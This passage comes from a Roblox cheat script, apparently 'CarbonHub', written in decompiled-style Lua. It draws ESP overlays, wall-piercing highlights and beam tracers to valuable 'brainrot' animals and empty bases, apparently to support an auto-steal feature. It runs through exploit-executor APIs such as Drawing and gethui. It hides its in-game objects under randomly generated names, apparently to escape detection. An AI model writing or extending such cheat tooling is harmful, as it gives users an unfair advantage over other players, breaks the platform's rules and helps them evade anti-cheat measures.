          rawset(label, "_" .. key, value)
          local instance = rawget(label, "_inst")
          if not instance then
            return
          end
          if key == "Position" then
            instance.Position = UDim2.fromOffset(value.X, value.Y)
          elseif key == "Color" then
            instance.TextColor3 = value
          elseif key == "Size" then
            instance.TextSize = value
          elseif key == "Outline" then
            instance.TextStrokeTransparency = value and 0 or 1
          elseif key == "Center" then
            instance.AnchorPoint = Vector2.new(value and 0.5 or 0, 0)
          elseif key == "Transparency" then
            instance.TextTransparency = 1 - value
          elseif key == "Text" or key == "Visible" then
            instance[key] = value
          end
        end,
      }
      local createGuiLine = function(p_586, p_587)
        local v_1111 = setmetatable({}, rec_60)
        rawset(
          v_1111,
          "_inst",
          makeUI("Frame", {
            BackgroundColor3 = p_587 or accent4,
            BorderSizePixel = 0,
            AnchorPoint = Vector2.new(0.5, 0.5),
            Visible = false,
            ZIndex = 2,
            Parent = pnl_46,
          })
        )
        rawset(v_1111, "_Thickness", p_586 or 1)
        rawset(v_1111, "_Color", p_587 or accent4)
        rawset(v_1111, "_From", point3)
        rawset(v_1111, "_To", point3)
        rawset(v_1111, "_Visible", false)
        rawset(v_1111, "_Transparency", 1)
        refreshGuiLine(v_1111)
        return v_1111
      end
      local createGuiText = function(p_588, p_589, p_590)
        local v_1112 = setmetatable({}, rec_61)
        rawset(
          v_1112,
          "_inst",
          makeUI("TextLabel", {
            BackgroundTransparency = 1,
            AutomaticSize = Enum.AutomaticSize.XY,
            Size = UDim2.fromOffset(0, 0),
            AnchorPoint = p_590 ~= false and Vector2.new(0.5, 0) or point3,
            Font = Enum.Font.GothamBold,
            TextSize = p_588 or 13,
            TextColor3 = p_589 or color5,
            TextStrokeColor3 = Color3.new(0, 0, 0),
            TextStrokeTransparency = 0,
            Text = "",
            Visible = false,
            ZIndex = 3,
            Parent = pnl_46,
          })
        )
        rawset(v_1112, "_Size", p_588 or 13)
        rawset(v_1112, "_Color", p_589 or color5)
        rawset(v_1112, "_Center", p_590 ~= false)
        rawset(v_1112, "_Outline", true)
        rawset(v_1112, "_Position", point3)
        rawset(v_1112, "_Visible", false)
        rawset(v_1112, "_Transparency", 1)
        return v_1112
      end
      actions._cf333 = function()
        local v_1113 = settings.eSPRenderer
        if v_1113 == "GUI" then
          return true
        end
        if v_1113 == "Drawing" then
          return not flag_79
        end
        return not flag_79 or userInputService3.TouchEnabled and not userInputService3.MouseEnabled
      end
      local createEspLine = function(p_591, p_592)
        if actions._cf333() then
          return createGuiLine(p_591, p_592)
        end
        if not flag_79 then
          return v_1109
        end
        local v_1114 = Drawing.new("Line")
        v_1114.Thickness = p_591 or 1
        v_1114.Color = p_592 or accent4
        v_1114.Transparency = 1
        v_1114.Visible = false
        return v_1114
      end
      local createEspText = function(p_593, p_594, p_595)
        if actions._cf333() then
          return createGuiText(p_593, p_594, p_595)
        end
        if not flag_79 then
          return v_1109
        end
        local v_1115 = Drawing.new("Text")
        v_1115.Size = p_593 or 13
        v_1115.Color = p_594 or color5
        v_1115.Center = p_595 ~= false
        v_1115.Outline = true
        v_1115.Transparency = 1
        v_1115.Visible = false
        v_1115.Font = 2
        return v_1115
      end
      local getNew5 = function()
        return makeUI("ImageLabel", {
          Size = UDim2.new(0, 34, 0, 34),
          BackgroundTransparency = 1,
          Image = "",
          Visible = false,
          ZIndex = 2,
          Parent = pnl_46,
        })
      end
      tbl_144 = {}
      local priorityBeamPool = {}
      local priorityTracerFolder = nil

      local function getPriorityTracerFolder()
        local cam = world2.CurrentCamera
        if not cam then return world2 end
        if not priorityTracerFolder or priorityTracerFolder.Parent ~= cam then
          priorityTracerFolder = cam:FindFirstChild("AH_PRIORITY_TRACERS")
          if not priorityTracerFolder then
            priorityTracerFolder = Instance.new("Folder")
            priorityTracerFolder.Name = "AH_PRIORITY_TRACERS"
            priorityTracerFolder:SetAttribute("__AH", true)
            priorityTracerFolder.Parent = cam
          end
        end
        return priorityTracerFolder
      end

      actions.clearPriorityTracers = function()
        for key, rec in pairs(priorityBeamPool) do
          if rec.beam then pcall(function() rec.beam:Destroy() end) end
          if rec.p0 then pcall(function() rec.p0:Destroy() end) end
          if rec.p1 then pcall(function() rec.p1:Destroy() end) end
          if rec.line then pcall(function() rec.line:Remove() end) end
        end
        table.clear(priorityBeamPool)
      end

      actions._cf334 = function()
        if state2.prioBeam and state2.prioBeam.Parent then
          return state2.prioBeam
        end
        local part8 = Instance.new("Part")
        part8.Anchored = true
        part8.CanCollide = false
        part8.CanQuery = false
        part8.CanTouch = false
        part8.Transparency = 1
        part8.Size = Vector3.new(0.05, 0.05, 0.05)
        part8.Locked = true
        part8.Parent = world2
        local attachment3 = Instance.new("Attachment")
        attachment3.Parent = part8
        local attachment4 = Instance.new("Attachment")
        attachment4.Parent = part8
        local beam5 = Instance.new("Beam")
        beam5.Attachment0 = attachment3
        beam5.Attachment1 = attachment4
        beam5.FaceCamera = true
        beam5.Segments = 1
        beam5.LightEmission = 0
        beam5.LightInfluence = 0
        beam5.Width0 = 0.18
        beam5.Width1 = 0.18
        local accentA = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent) == "Color3" and CarbonTheme.Accent or Color3.fromRGB(0, 195, 255)
        local accentB = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent2) == "Color3" and CarbonTheme.Accent2 or accentA
        beam5.Color = ColorSequence.new(accentA, accentB)
        beam5.Transparency = NumberSequence.new(0.05)
        pcall(function() beam5.AlwaysOnTop = true end)
        pcall(function() beam5.ZOffset = 2 end)
        beam5.Enabled = false
        beam5.Parent = part8
        part8:SetAttribute("__AH", true)
        beam5:SetAttribute("__AH", true)
        local v_1116 = state2
        local v_1117 = state2
        local v_1118 = state2
        state2.prioAnchor = part8
        v_1116.prioAtt0 = attachment3
        v_1117.prioAtt1 = attachment4
        v_1118.prioBeam = beam5
        return beam5
      end

      actions.hidePriorityBeam = function()
        actions.clearPriorityTracers()
        if state2.prioBeam then
          state2.prioBeam.Enabled = false
        end
      end

      actions.refreshPriorityTracers = function()
        if not running2 or settings.quickHide or not settings.priorityKeys or #settings.priorityKeys == 0 then
          if next(priorityBeamPool) ~= nil then
            actions.clearPriorityTracers()
          end
          return
        end

        local cam = world2.CurrentCamera
        if not cam then
          actions.clearPriorityTracers()
          return
        end

        local accentColor = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent) == "Color3" and CarbonTheme.Accent or Color3.fromRGB(0, 195, 255)
        local accentColor2 = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent2) == "Color3" and CarbonTheme.Accent2 or accentColor
        local beamColorSeq = ColorSequence.new(accentColor, accentColor2)

        local root = actions.getCharacterRoot()
        local originPos = root and (root.Position - Vector3.new(0, 0.4, 0))
          or (cam.CFrame.Position - Vector3.new(0, 1.2, 0))

        local folder = getPriorityTracerFolder()
        local seenKeys = {}

        for _, animal in ipairs(state2.brainrots or {}) do
          local key = actions._cf217(animal)
          local rank = state2.priorityRanks and state2.priorityRanks[key]
          if rank then
            seenKeys[key] = true
            local targetPos = nil
            if animal.prompt and animal.prompt.Parent and animal.prompt.Parent:IsA("BasePart") then
              targetPos = animal.prompt.Parent.Position
            elseif animal.position then
              targetPos = animal.position
            else
              local model = actions.getAnimalModel and actions.getAnimalModel(animal)
              if model then
                targetPos = model:IsA("BasePart") and model.Position or (model:IsA("Model") and model:GetPivot().Position)
              end
            end

            if targetPos then
              local rec = priorityBeamPool[key]
              if not rec or not rec.beam or not rec.beam.Parent or not rec.p0.Parent or not rec.p1.Parent then
                if rec then
                  if rec.beam then pcall(function() rec.beam:Destroy() end) end
                  if rec.p0 then pcall(function() rec.p0:Destroy() end) end
                  if rec.p1 then pcall(function() rec.p1:Destroy() end) end
                  if rec.line then pcall(function() rec.line:Remove() end) end
                end

                local p0 = Instance.new("Part")
                p0.Name = "AH_PrioP0"
                p0.Anchored = true
                p0.CanCollide = false
                p0.CanQuery = false
                p0.CanTouch = false
                p0.CastShadow = false
                p0.Transparency = 1
                p0.Size = Vector3.new(0.05, 0.05, 0.05)
                p0:SetAttribute("__AH", true)
                p0.Parent = folder

                local a0 = Instance.new("Attachment")
                a0.Name = "AH_Att0"
                a0.Parent = p0

                local p1 = Instance.new("Part")
                p1.Name = "AH_PrioP1"
                p1.Anchored = true
                p1.CanCollide = false
                p1.CanQuery = false
                p1.CanTouch = false
                p1.CastShadow = false
                p1.Transparency = 1
                p1.Size = Vector3.new(0.05, 0.05, 0.05)
                p1:SetAttribute("__AH", true)
                p1.Parent = folder

                local a1 = Instance.new("Attachment")
                a1.Name = "AH_Att1"
                a1.Parent = p1

                local beam = Instance.new("Beam")
                beam.Name = "AH_PriorityBeam"
                beam.Attachment0 = a0
                beam.Attachment1 = a1
                beam.FaceCamera = true
                beam.Segments = 1
                beam.Width0 = 0.18
                beam.Width1 = 0.18
                beam.LightEmission = 0
                beam.LightInfluence = 0
                beam.Transparency = NumberSequence.new(0.05)
                beam.Color = beamColorSeq
                pcall(function() beam.AlwaysOnTop = true end)
                pcall(function() beam.ZOffset = 2 end)
                beam:SetAttribute("__AH", true)
                beam.Parent = p0

                rec = { beam = beam, p0 = p0, p1 = p1, a0 = a0, a1 = a1 }
                priorityBeamPool[key] = rec
              end

              rec.p0.CFrame = CFrame.new(originPos)
              rec.p1.CFrame = CFrame.new(targetPos)
              rec.beam.Width0 = 0.18
              rec.beam.Width1 = 0.18
              rec.beam.LightEmission = 0
              rec.beam.LightInfluence = 0
              rec.beam.Color = beamColorSeq
              rec.beam.Enabled = true
            end
          end
        end

        for key, rec in pairs(priorityBeamPool) do
          if not seenKeys[key] then
            if rec.beam then pcall(function() rec.beam:Destroy() end) end
            if rec.p0 then pcall(function() rec.p0:Destroy() end) end
            if rec.p1 then pcall(function() rec.p1:Destroy() end) end
            priorityBeamPool[key] = nil
          end
        end
      end
      actions.createEspLine = createEspLine
      actions.createEspText = createEspText
      tbl_145 = {}
      local v_1119 = actions.getHighlightFolder()
      local function fn_371(p_596)
        local v_1120 = tbl_145[p_596]
        if v_1120 and v_1120.bb.Parent then
          return v_1120
        end
        local billboardGui2 = Instance.new("BillboardGui")
        billboardGui2.Size = UDim2.fromOffset(120, 26)
        billboardGui2.StudsOffsetWorldSpace = Vector3.new(0, 3, 0)
        billboardGui2.AlwaysOnTop = true
        billboardGui2.MaxDistance = 1e9
        billboardGui2.Enabled = false
        local lbl_10 = Instance.new("TextLabel")
        lbl_10.BackgroundTransparency = 1
        lbl_10.Size = UDim2.fromScale(1, 1)
        lbl_10.Font = Enum.Font.GothamBold
        lbl_10.TextSize = 20
        lbl_10.TextColor3 = Color3.fromRGB(120, 230, 255)
        lbl_10.TextStrokeTransparency = 0.4
        lbl_10.Text = ""
        lbl_10.Parent = billboardGui2
        billboardGui2.Parent = v_1119
        local rec_62 = { bb = billboardGui2, label = lbl_10, adornee = nil }
        tbl_145[p_596] = rec_62
        return rec_62
      end
      actions.timerBoards = function()
        local v_1121 = settings.baseESP and settings.baseTimerESP and not settings.quickHide and true
          or false
        state2.timerBoardsShown = v_1121
        if not v_1121 then
          for idx_57 = 1, #tbl_145 do
            tbl_145[idx_57].bb.Enabled = false
          end
          return
        end
        local v_1122 = typeof(CarbonTheme.Accent2) == "Color3"
            and actions._cf195(CarbonTheme.Accent2, state2.espFallback2)
          or state2.espFallback2
        local v_1123 = typeof(CarbonTheme.Accent) == "Color3"
            and actions._cf195(CarbonTheme.Accent, state2.espFallback1)
          or state2.espFallback1
        local num_100 = 0
        for _, el_195 in ipairs(state2.baseTimerCache) do
          local part9 = el_195.part
          if part9 and part9.Parent then
            num_100 += 1
            local v_1124 = fn_371(num_100)
            if v_1124.adornee ~= part9 then
              v_1124.adornee = part9
              v_1124.bb.Adornee = part9
            end
            if v_1124.label.Text ~= el_195.text then
              v_1124.label.Text = el_195.text
            end
            local v_1125 = el_195.col == 3 and state2.timerOpen
              or el_195.col == 2 and v_1123
              or v_1122
            if v_1124.label.TextColor3 ~= v_1125 then
              v_1124.label.TextColor3 = v_1125
            end
            if not v_1124.bb.Enabled then
              v_1124.bb.Enabled = true
            end
          end
        end
        for idx_58 = num_100 + 1, #tbl_145 do
          tbl_145[idx_58].bb.Enabled = false
        end
      end
      actions.timerBoards = profiler:Wrap("Timer boards", actions.timerBoards, "elapsed")
      local rec_63 = { lines = {}, name = v_1109, info = v_1109, icons = {}, lineN = 0 }
      for idx_59 = 1, 12 do
        rec_63.lines[idx_59] = v_1109
      end
      for idx_60 = 1, 4 do
        rec_63.icons[idx_60] = v_1109
      end
    end
    local fn_372, fn_373
    do
      local hideEspEntry = function(entry)
        if not entry then
          return
        end
        for _, line in ipairs(entry.lines or {}) do
          line.Visible = false
        end
        for _, icon in ipairs(entry.icons or {}) do
          icon.Visible = false
        end
        if entry.name then
          entry.name.Visible = false
        end
        if entry.info then
          entry.info.Visible = false
        end
      end
      actions.updateEspCamera = function()
        local camera = world2.CurrentCamera
        state2.espCamera = camera
        state2.espViewport = camera and camera.ViewportSize or Vector2.zero
        return camera
      end
      actions.updateEspCamera = profiler:Wrap("ESP camera", actions.updateEspCamera, "elapsed")
      actions.projectEspPoint = function(position)
        local camera = world2.CurrentCamera
        if not camera then
          return nil, false
        end
        local point, visible = camera:WorldToViewportPoint(position)
        return Vector2.new(point.X, point.Y), visible and point.Z > 0
      end
      local tbl_146 = {}
      local position31 = Vector3.new(-1, -1, -1)
      local position32 = Vector3.new(1, -1, -1)
      local position33 = Vector3.new(1, -1, 1)
      local position34 = Vector3.new(-1, -1, 1)
      local position35 = Vector3.new(-1, 1, -1)
      local position36 = Vector3.new(1, 1, -1)
      local position37 = Vector3.new(1, 1, 1)
      local new9 = Vector3.new
      local v_1126 = -1
      local num_101 = 1
      local num_102 = 1
      tbl_146[1] = position31
      tbl_146[2] = position32
      tbl_146[3] = position33
      tbl_146[4] = position34
      tbl_146[5] = position35
      tbl_146[6] = position36
      tbl_146[7] = position37
      do
        local values = table.pack(new9(v_1126, num_101, num_102))
        table.move(values, 1, values.n, 8, tbl_146)
      end
      table.create(8, 0)
      table.create(8, 0)
      actions.getEspBounds = function(model)
        if not model or not model.Parent then
          return nil
        end
        local camera = world2.CurrentCamera
        if not camera then
          return nil
        end
        local transform, size
        if model:IsA("Model") then
          transform, size = model:GetBoundingBox()
        elseif model:IsA("BasePart") then
          transform, size = model.CFrame, model.Size
        else
          return nil
        end
        local minimum = Vector2.new(math.huge, math.huge)
        local maximum = Vector2.new(-math.huge, -math.huge)
        local anyVisible = false
        for _, corner in ipairs(tbl_146) do
          local world = transform:PointToWorldSpace(
            Vector3.new(corner.X * size.X / 2, corner.Y * size.Y / 2, corner.Z * size.Z / 2)
          )
          local point, visible = camera:WorldToViewportPoint(world)
          if point.Z > 0 then
            minimum = Vector2.new(math.min(minimum.X, point.X), math.min(minimum.Y, point.Y))
            maximum = Vector2.new(math.max(maximum.X, point.X), math.max(maximum.Y, point.Y))
            anyVisible = anyVisible or visible
          end
        end
        if not anyVisible then
          return nil
        end
        return minimum, maximum
      end
      actions.clearEspPool = function()
        for idx_61 = 1, #tbl_144 do
          local v_1127 = tbl_144[idx_61]
          if v_1127 then
            hideEspEntry(v_1127)
            local function fn_375()
              v_1127.name:Remove()
            end
            fn_375()
            if v_1127.info then
              local function fn_376()
                v_1127.info:Remove()
              end
              fn_376()
            end
            for idx_62 = 1, #v_1127.lines do
              local function fn_377()
                v_1127.lines[idx_62]:Remove()
              end
              fn_377()
            end
            for idx_63 = 1, #v_1127.icons do
              local function fn_378()
                v_1127.icons[idx_63]:Destroy()
              end
              fn_378()
            end
            tbl_144[idx_61] = nil
          end
        end
        state2.espDirty = false
      end
      actions.allocateEspPool = function()
        local target = math.clamp(state2.espWant or 24, 0, 256)
        while #tbl_144 < target do
          local entry = {
            lines = {},
            icons = {},
            lineN = 0,
            name = actions.createEspText(13),
            info = actions.createEspText(11),
          }
          tbl_144[#tbl_144 + 1] = entry
        end
        local lineCount = math.max(state2.espWantLines or 4, 4)
        for _, entry in ipairs(tbl_144) do
          while #entry.lines < lineCount do
            entry.lines[#entry.lines + 1] = actions.createEspLine(1)
          end
          entry.lineN = #entry.lines
        end
        state2.espWant = 0
      end
      actions.allocateEspPool = profiler:Wrap("ESP allocation", actions.allocateEspPool, "elapsed")
      local tbl_147 = {}
      for k_60, el_196 in pairs({ Triangle = 3, Circle = 32, Star = 10 }) do
        local tbl_148 = {}
        for idx_64 = 0, el_196 - 1 do
          local v_1128 = -1.5707963267948966 + idx_64 * 3.1415926535897931 * 2 / el_196
          local v_1129 = k_60 == "Star" and idx_64 % 2 == 1 and 0.45 or 1
          local v_1130 = idx_64 + 1
          local sin2 = math.sin
          tbl_148[v_1130] = Vector2.new(math.cos(v_1128), sin2(v_1128)) * v_1129
        end
        tbl_147[k_60] = tbl_148
      end
      local highlight = nil
      fn_372 = function(p_597)
        if p_597 then
          if not highlight or not highlight.Parent then
            highlight = Instance.new("Highlight")
            highlight.FillTransparency = 1
            highlight.OutlineTransparency = 0
            highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
            highlight.Parent = actions.getHighlightFolder()
          end
          highlight.FillColor = Color3.fromRGB(255, 200, 35)
          highlight.OutlineColor = Color3.fromRGB(255, 220, 90)
          actions.markCategory(p_597, "Target", highlight.FillColor)
          if highlight.Adornee ~= p_597 then
            highlight.Adornee = p_597
          end
        elseif highlight then
          highlight:Destroy()
          highlight = nil
        end
      end
      local tbl_149 = {}
      local function fn_379(p_598, p_599)
        if p_599 then
          actions.applyChams(p_598, false, "Clone")
          tbl_149[p_598] = true
        else
          actions.removeChams(p_598)
          tbl_149[p_598] = nil
        end
      end
      fn_373 = function()
        for k_61 in pairs(tbl_149) do
          actions.removeChams(k_61)
          tbl_149[k_61] = nil
        end
      end
      local tbl_150 = {}
      local num_103 = 0
      actions.clearPriorityHighlights = function()
        for k_62, el_197 in pairs(tbl_150) do
          el_197.hl:Destroy()
          tbl_150[k_62] = nil
        end
      end
      actions.refreshPriorityHighlights = function()
        if settings.quickHide or (not settings.autoStealPriority and (not settings.priorityKeys or #settings.priorityKeys == 0)) then
          actions.clearPriorityHighlights()
          return
        end
        num_103 += 1
        local color9 = typeof(CarbonTheme) == "table" and typeof(CarbonTheme.Accent) == "Color3" and CarbonTheme.Accent or Color3.fromRGB(0, 195, 255)
        for _, el_198 in ipairs(state2.brainrots) do
          if actions.isPriorityAnimal(el_198) then
            local v_1131 = actions.getAnimalModel(el_198)
            if v_1131 and v_1131.Parent then
              local rec_64 = tbl_150[v_1131]
              if not rec_64 then
                local highlight2 = Instance.new("Highlight")
                highlight2.Name = "CarbonHubPriority"
                local alwaysOnTop = Enum.HighlightDepthMode.AlwaysOnTop
                highlight2.Adornee = v_1131
                highlight2.DepthMode = alwaysOnTop
                highlight2.FillColor = color9
                highlight2.OutlineColor = color9
                highlight2.FillTransparency = 0.8
                highlight2:SetAttribute("__AH", true)
                highlight2.Parent = actions.getHighlightFolder()
                rec_64 = { hl = highlight2 }
                tbl_150[v_1131] = rec_64
              else
                rec_64.hl.FillColor = color9
                rec_64.hl.OutlineColor = color9
              end
              rec_64.stamp = num_103
              rec_64.hl.OutlineTransparency = 0.08 + 0.08 * math.sin(os.clock() * 4)
              actions.markCategory(v_1131, "Priority", color9)
            end
          end
        end
        for k_63, el_199 in pairs(tbl_150) do
          if el_199.stamp ~= num_103 or not k_63.Parent then
            el_199.hl:Destroy()
            tbl_150[k_63] = nil
          end
        end
      end

      trackConnection2(runService3.Heartbeat:Connect(function()
        if actions.refreshPriorityTracers then
          actions.refreshPriorityTracers()
        end
        if actions.refreshPriorityHighlights then
          actions.refreshPriorityHighlights()
        end
      end))
      actions.clearVisualEffects = function()
        for _, el_200 in ipairs(tbl_144) do
          hideEspEntry(el_200)
        end
        actions.hidePriorityBeam()
        actions.clearPriorityHighlights()
        for _, el_201 in ipairs(tbl_145) do
          el_201.bb.Enabled = false
        end
        state2.timerBoardsShown = false
        if state2.timerHudPush then
          state2.timerHudPush()
        end
        local function fn_380()
          fn_372(nil)
        end
        fn_380()
        if state2.semiHl then
          state2.semiHl:Destroy()
          state2.semiHl = nil
        end
        fn_373()
        actions._cf328()
        actions._cf331()
        if actions._cf322 then
          actions._cf322()
        end
        if actions.clearPublicSlotVisuals then
          actions.clearPublicSlotVisuals()
        end
        actions.clearChams()
        actions._cf312()
        actions._cf311()
        actions._cf310()
        actions._cf325()
      end
      local function fn_399()
        local v_1132 = utf8.char(11015)
        local tbl_151 = {}
        local position38 = Vector3.new(-342.439, 10.399, 113.107)
        local position39 = Vector3.new(-342.439, 10.465, 6.107)
        local position40 = Vector3.new(-476.752, 10.465, 114.107)
        local position41 = Vector3.new(-476.752, 10.465, 7.107)
        local position42 = Vector3.new(-342.44, 10.464, 220.107)
        local position43 = Vector3.new(-476.752, 10.465, 221.107)
        local position44 = Vector3.new(-342.439, 10.465, -100.893)
        local new10 = Vector3.new
        tbl_151[1] = position38
        tbl_151[2] = position39
        tbl_151[3] = position40
        tbl_151[4] = position41
        tbl_151[5] = position42
        tbl_151[6] = position43
        tbl_151[7] = position44
        do
          local values = table.pack(new10(-476.752, 10.465, -99.893))
          table.move(values, 1, values.n, 8, tbl_151)
        end
        Color3.fromRGB(255, 60, 60)
        local color10 = Color3.fromRGB(255, 60, 60)
        local color11 = Color3.fromRGB(255, 255, 255)
        local tbl_152 = {
          { 18.5, 1.531, -14.476, 90 },
          { 18.5, 1.531, -6.976, 90 },
          { 18.5, 1.531, 0.524, 90 },
          { 18.5, 1.531, 8.024, 90 },
          { 18.5, 1.531, 15.524, 90 },
          { -18.536, 1.531, 15.524, -90 },
          { -18.536, 1.531, 8.024, -90 },
          { -18.536, 1.531, 0.524, -90 },
          { -18.536, 1.531, -6.976, -90 },
          { -18.536, 1.531, -14.476, -90 },
          { 18.5, 19.531, -14.476, 90 },
          { 18.5, 19.531, -6.976, 90 },
          { 18.5, 19.531, 0.524, 90 },
          { 18.5, 19.531, 8.024, 90 },
          { 18.5, 19.531, 15.524, 90 },
          { -18.38, 19.531, -14.452, -90 },
          { -18.38, 19.531, -6.952, -90 },
          { -18.38, 19.531, 0.548, -90 },
          { 18.5, 36.531, -12.476, 90 },
          { 18.5, 36.531, -4.976, 90 },
          { 18.5, 36.531, 2.524, 90 },
          { 18.5, 36.531, 10.024, 90 },
          { 18.5, 36.531, 17.524, 90 },
          { -18.472, 36.531, -12.501, -90 },
          { -18.471, 36.531, -5.001, -90 },
          { -18.471, 36.531, 2.499, -90 },
          { -18.471, 36.531, 9.999, -90 },
          { -18.471, 36.531, 17.499, -90 },
        }
        Vector3.new(6, 0.25, 6)
        Vector3.new(4, 0.25, 4)
        local v_1133 = typeof(gethui) == "function" and gethui() or services.CoreGui
        local tbl_153 = {}
        local tbl_154 = {}
        local tbl_155 = {}
        local num_104 = 0
        local tbl_156 = {}
        local flag_80 = false
        local tbl_157 = {}
        local tbl_158 = {}
        local cf3 = nil
        local tbl_159 = {}
        local flag_81 = false
        local plots2 = nil
        local num_105 = 0
        local flag_82 = false
        local tbl_160 = {}
        local onU7getpropertychangedsignalcframeconnect = nil
        local v_1134 = nil
        local v_1135 = nil
        local function fn_381(p_600)
          table.insert(tbl_159, p_600)
          return p_600
        end
        local getFormat = function()
          return string.format(
            "%04x%04x%04x%04x",
            math.random(0, 65535),
            math.random(0, 65535),
            math.random(0, 65535),
            math.random(0, 65535)
          )
        end
        local function fn_382()
          if v_1134 and v_1134.Parent and v_1135 and v_1135.Parent then
            return
          end
          local part10 = Instance.new("Part")
          part10.Name = getFormat()
          local flag_83 = false
          local flag_84 = false
          part10.Anchored = true
          part10.CanCollide = false
          part10.CanQuery = flag_83
          part10.CanTouch = flag_84
          part10.Transparency = 1
          part10.Size = Vector3.new(1, 1, 1)
          part10.Parent = v_1133
          local billboardGui3 = Instance.new("BillboardGui")
          billboardGui3.Name = getFormat()
          billboardGui3.Adornee = part10
          billboardGui3.Size = UDim2.fromScale(32, 13)
          billboardGui3.StudsOffset = Vector3.new(0, 10, 0)
          billboardGui3.MaxDistance = math.huge
          billboardGui3.AlwaysOnTop = true
          billboardGui3.LightInfluence = 0
          billboardGui3.Enabled = false
          billboardGui3.Parent = part10
          local lbl_11 = Instance.new("TextLabel", billboardGui3)
          lbl_11.Name = getFormat()
          lbl_11.BackgroundTransparency = 1
          lbl_11.AnchorPoint = Vector2.new(0.5, 0.5)
          lbl_11.Position = UDim2.fromScale(0.5, 0.3)
          lbl_11.Size = UDim2.fromScale(0.95, 0.5)
          lbl_11.Font = Enum.Font.GothamBlack
          lbl_11.Text = v_1132 .. "  NEXT  " .. v_1132
          lbl_11.TextScaled = true
          lbl_11.TextColor3 = color10
          lbl_11.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
          lbl_11.TextStrokeTransparency = 0
          local lbl_12 = Instance.new("TextLabel", billboardGui3)
          lbl_12.Name = getFormat()
          lbl_12.BackgroundTransparency = 1
          lbl_12.AnchorPoint = Vector2.new(0.5, 0.5)
          lbl_12.Position = UDim2.fromScale(0.5, 0.72)
          lbl_12.Size = UDim2.fromScale(0.95, 0.42)
          lbl_12.Font = Enum.Font.GothamBlack
          lbl_12.Text = "EMPTY BASE"
          lbl_12.TextScaled = true
          lbl_12.TextColor3 = color11
          lbl_12.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
          lbl_12.TextStrokeTransparency = 0
          v_1134 = part10
          v_1135 = billboardGui3
        end
        local function fn_383()
          if v_1135 and v_1135.Enabled then
            v_1135.Enabled = false
          end
        end
        local function fn_385()
          if v_1134 then
            local function fn_384()
              v_1134:Destroy()
            end
            fn_384()
          end
          v_1134 = nil
          v_1135 = nil
        end
        local clearPublicSlotBoxes = function()
          for plot, slots in pairs(tbl_153) do
            for _, record in pairs(slots) do
              if record.box then
                record.box:Destroy()
              end
            end
            tbl_153[plot] = nil
          end
          table.clear(tbl_154)
          table.clear(tbl_155)
          num_104 = 0
        end
        local function fn_387(p_601, p_602)
          if not p_601 or not running2 or not flag_81 or not settings.pubSlotESP or settings.quickHide then
            return
          end
          local tbl_161 = tbl_154[p_601]
          if not tbl_161 then
            tbl_161 = {}
            tbl_154[p_601] = tbl_161
          end
          local v_1136 = p_602 or 1
          p_602 = p_602 or #tbl_152
          local v_1137 = os.clock() + 0.2
          for idx_65 = v_1136, p_602 do
            if tbl_152[idx_65] and not tbl_161[idx_65] then
              tbl_161[idx_65] = true
              num_104 += 1
              tbl_155[num_104] = { plot = p_601, index = idx_65, ready = v_1137 }
            end
          end
        end
        local function fn_388()
          if not plots2 then
            return
          end
          for k_64 in pairs(tbl_153) do
            if not k_64.Parent then
              fn_387(k_64)
            end
          end
          for _, el_202 in ipairs(plots2:GetChildren()) do
            fn_387(el_202)
          end
        end
        local function fn_389(p_603)
          local v_1138 = actions.isLocalOwner(actions.getPlotOwner(p_603)) == true
          if tbl_156[p_603] ~= v_1138 then
            tbl_156[p_603] = v_1138
            fn_387(p_603)
          end
        end
        local function fn_390(label3)
          local flag_85 = true
          local getText2 = function()
            return label3.Text
          end
          local v_1139 = getText2()
          if not flag_85 or type(v_1139) ~= "string" then
            return false
          end
          return v_1139:gsub("^%s+", ""):gsub("%s+$", "") == "Empty Base"
        end
        local function fn_391(target18)
          local position45 = target18.Position
          local v_1140 = nil
          local v_1141 = nil
          for k_65, el_203 in ipairs(tbl_151) do
            local v_1142 = position45.X - el_203.X
            local v_1143 = position45.Z - el_203.Z
            local v_1144 = math.sqrt(v_1142 * v_1142 + v_1143 * v_1143)
            if not v_1140 or v_1144 < v_1140 then
              v_1140 = v_1144
              v_1141 = k_65
            end
          end
          return v_1140 and v_1140 <= 6 and v_1141 or nil
        end
        local function fn_392()
          cf3 = nil
          for idx_66 = 1, #tbl_151 do
            local v_1145 = tbl_157[idx_66]
            if v_1145 and v_1145.label and v_1145.label.Parent and fn_390(v_1145.label) then
              cf3 = v_1145.cf
              return
            end
          end
        end
        local function fn_393(p_604, p_605)
          if tbl_158[p_604] then
            return
          end
          tbl_158[p_604] = p_604:GetPropertyChangedSignal("Text"):Connect(function()
            fn_392()
            fn_389(p_605)
          end)
        end
        local function fn_394(p_606)
          table.clear(tbl_157)
          local tbl_162 = {}
          local tbl_163 = {}
          for _, el_204 in ipairs(p_606:GetChildren()) do
            local plotSign5 = el_204:FindFirstChild("PlotSign")
            local v_1146 = plotSign5 and plotSign5:FindFirstChild("Model")
            plotSign5 = plotSign5 and plotSign5:FindFirstChild("SurfaceGui")
            plotSign5 = plotSign5 and plotSign5:FindFirstChild("Frame")
            plotSign5 = plotSign5 and plotSign5:FindFirstChild("TextLabel")
            if v_1146 and v_1146:IsA("Model") and plotSign5 and plotSign5:IsA("TextLabel") then
              local v_1147 = v_1146:GetBoundingBox()
              local v_1148 = fn_391(v_1147)
              if v_1148 then
                tbl_157[v_1148] = { label = plotSign5, cf = v_1147 }
                tbl_162[plotSign5] = true
                fn_393(plotSign5, el_204)
              end
              for _, el_205 in ipairs(v_1146:GetDescendants()) do
                if el_205:IsA("BasePart") then
                  tbl_163[el_205] = true
                  if not tbl_160[el_205] then
                    local v_1149 = tbl_160
                    local tbl_164 = {}
                    local connection6 = el_205
                      :GetPropertyChangedSignal("CFrame")
                      :Connect(onU7getpropertychangedsignalcframeconnect)
                    local v_1150 = el_205:GetPropertyChangedSignal("Size")
                    local connect15 = v_1150.Connect
                    tbl_164[1] = connection6
                    do
                      local values = table.pack(connect15(v_1150, onU7getpropertychangedsignalcframeconnect))
                      table.move(values, 1, values.n, 2, tbl_164)
                    end
                    v_1149[el_205] = tbl_164
                  end
                end
              end
              fn_389(el_204)
            end
          end
          for k_66 in pairs(tbl_156) do
            if not k_66:IsDescendantOf(p_606) then
